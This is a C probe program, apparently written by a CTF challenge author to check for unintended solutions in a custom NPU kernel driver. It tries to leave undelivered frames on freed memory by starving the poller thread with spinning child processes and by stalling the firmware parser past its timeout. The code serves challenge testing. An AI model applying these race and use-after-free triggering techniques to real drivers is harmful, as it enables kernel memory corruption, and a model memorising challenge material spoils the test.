/*
 * cheese2.c - second unintended-solution probe (NOT shipped).
 *
 * Three remaining ways to get an undelivered frame onto a freed block with an
 * HONEST coprocessor, i.e. without Bug 1:
 *
 *  A. C2H overflow by poller starvation. The firmware's c2h_push() has no
 *     space check either. The main VM is -smp 1, so the npu_poller kthread
 *     competes with the player's own threads. Starve it while the firmware
 *     keeps answering PROCESS messages and the 32-slot C2H ring wraps,
 *     destroying RESULTs that were already produced.
 *  B. Parser stall past the 2 s npu_mbox_request timeout. A max-size model is
 *     ~1.04M nodes at NIM_DIGEST_ROUNDS each. If the parse outlasts the
 *     timeout, NPU_SUBMIT returns -ETIMEDOUT and RELEASES d->lock while the
 *     firmware is still parsing - so frames armed in that window sit unread
 *     well past release()'s reply deadline (now 3 s).
 *  C. B and A combined: arm into a firmware that is busy parsing.
 */
#define _GNU_SOURCE
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <errno.h>
#include <time.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/wait.h>

#include "mbox.h"
#include "nim.h"
#include "npu_uapi.h"

#define NSESS   32
#define SPIN    6
#define ROUNDS  40

static int g_fd;
static uint32_t tk[NSESS][NPU_MAX_ARM];
static int nt[NSESS];

static uint64_t now_us(void)
{
	struct timespec ts;
	clock_gettime(CLOCK_MONOTONIC, &ts);
	return (uint64_t)ts.tv_sec * 1000000 + ts.tv_nsec / 1000;
}

/* arm every session, then close them all immediately */
static int churn(void)
{
	int fds[NSESS], i, armed = 0;

	for (i = 0; i < NSESS; i++) {
		struct npu_run a;
		fds[i] = open(NPU_DEV_NODE, O_RDWR);
		if (fds[i] < 0) { fds[i] = -1; nt[i] = 0; continue; }
		memset(&a, 0, sizeof(a));
		a.count = NPU_MAX_ARM;
		a.tickets = (uint64_t)(uintptr_t)tk[i];
		nt[i] = (ioctl(fds[i], NPU_RUN, &a) == 0) ? NPU_MAX_ARM : 0;
		if (nt[i]) armed++;
	}
	for (i = 0; i < NSESS; i++)
		if (fds[i] >= 0) close(fds[i]);
	return armed;
}

/* count frames that are still undelivered -> their block is already freed */
static int stale(void)
{
	int i, f, n = 0;
	for (i = 0; i < NSESS; i++)
		for (f = 0; f < nt[i]; f++) {
			struct npu_result r;
			memset(&r, 0, sizeof(r));
			r.ticket = tk[i][f];
			if (ioctl(g_fd, NPU_GET_RESULT, &r) && errno == EAGAIN)
				n++;
		}
	return n;
}

/* stage the largest legal model: every node slot valid, so every node pays the
 * full digest fold - the most expensive parse the format allows. */
static uint32_t stage_max_model(unsigned char *data, uint64_t size)
{
	struct nim_header *h = (struct nim_header *)data;
	struct nim_node *n;
	uint32_t count, i;

	memset(data, 0, sizeof(*h));
	h->magic = NIM_MAGIC;
	h->version = NIM_VERSION;
	h->node_off = sizeof(*h);
	count = (uint32_t)((size - sizeof(*h)) / sizeof(struct nim_node));
	h->node_count = count;
	n = (struct nim_node *)(data + sizeof(*h));
	for (i = 0; i < count; i++) {
		n[i].slot = 0;          /* valid -> folded, not skipped */
		n[i].flags = i;
		n[i].value = i;
	}
	return count;
}

int main(void)
{
	unsigned char *data;
	pid_t sp[SPIN];
	int i, r, worst = 0, tot = 0;
	uint64_t t0, dt, slowest = 0;
	uint32_t count;

	g_fd = open(NPU_DEV_NODE, O_RDWR);
	if (g_fd < 0) { printf("CHEESE2: no /dev/npu\n"); return 1; }
	/* data area size is the fixed window (NPU_INFO ioctl was removed) */

	/* ---- A: starve the poller while churning frames ---- */
	for (i = 0; i < SPIN; i++) {
		sp[i] = fork();
		if (sp[i] == 0) { for (;;) __asm__ volatile(""); }
	}
	for (r = 0; r < ROUNDS; r++) {
		int armed = churn(), n = stale();
		tot += n;
		if (n > worst) worst = n;
		if (n) printf("CHEESE2: A round %d: armed %d, %d stale\n", r, armed, n);
	}
	for (i = 0; i < SPIN; i++) { kill(sp[i], 9); waitpid(sp[i], NULL, 0); }
	printf("CHEESE2: A poller-starvation: %d stale across %d rounds (worst %d)\n",
	       tot, ROUNDS, worst);

	/* ---- B: how long can a legal model keep the parser busy? ---- */
	data = mmap(NULL, (size_t)MBOX_DATA_SIZE, PROT_READ | PROT_WRITE, MAP_SHARED, g_fd, 0);
	if (data == MAP_FAILED) { printf("CHEESE2: mmap failed\n"); return 1; }
	count = stage_max_model(data, (size_t)MBOX_DATA_SIZE);
	for (r = 0; r < 3; r++) {
		struct npu_submit sub;
		memset(&sub, 0, sizeof(sub));
		sub.model_len = (uint32_t)(size_t)MBOX_DATA_SIZE;
		sub.model = (uint64_t)(uintptr_t)data;
		t0 = now_us();
		i = ioctl(g_fd, NPU_SUBMIT, &sub);
		dt = now_us() - t0;
		if (dt > slowest) slowest = dt;
		printf("CHEESE2: B submit %u nodes -> rc=%d errno=%d in %llu us\n",
		       count, i, i ? errno : 0, (unsigned long long)dt);
	}
	printf("CHEESE2: B slowest parse %llu us (SUBMIT timeout is 2000000 us, "
	       "release deadline is 3000000 us)\n", (unsigned long long)slowest);

	/* ---- C: arm while the parser is busy with the max model ---- */
	tot = 0;
	for (r = 0; r < 6; r++) {
		pid_t p = fork();
		if (p == 0) {                       /* child: keep parser busy */
			struct npu_submit sub;
			int fd2 = open(NPU_DEV_NODE, O_RDWR);
			memset(&sub, 0, sizeof(sub));
			sub.model_len = (uint32_t)(size_t)MBOX_DATA_SIZE;
			sub.model = (uint64_t)(uintptr_t)data;
			if (fd2 >= 0) ioctl(fd2, NPU_SUBMIT, &sub);
			_exit(0);
		}
		usleep(2000);                       /* let the LOAD get in first */
		{
			int n;
			churn();
			n = stale();
			tot += n;
			if (n) printf("CHEESE2: C round %d: %d stale\n", r, n);
		}
		waitpid(p, NULL, 0);
	}
	printf("CHEESE2: C arm-during-parse: %d stale\n", tot);

	printf("CHEESE2: %s\n", (worst || tot) ? "DANGLE-FOUND" : "NO-DANGLE");
	return 0;
}
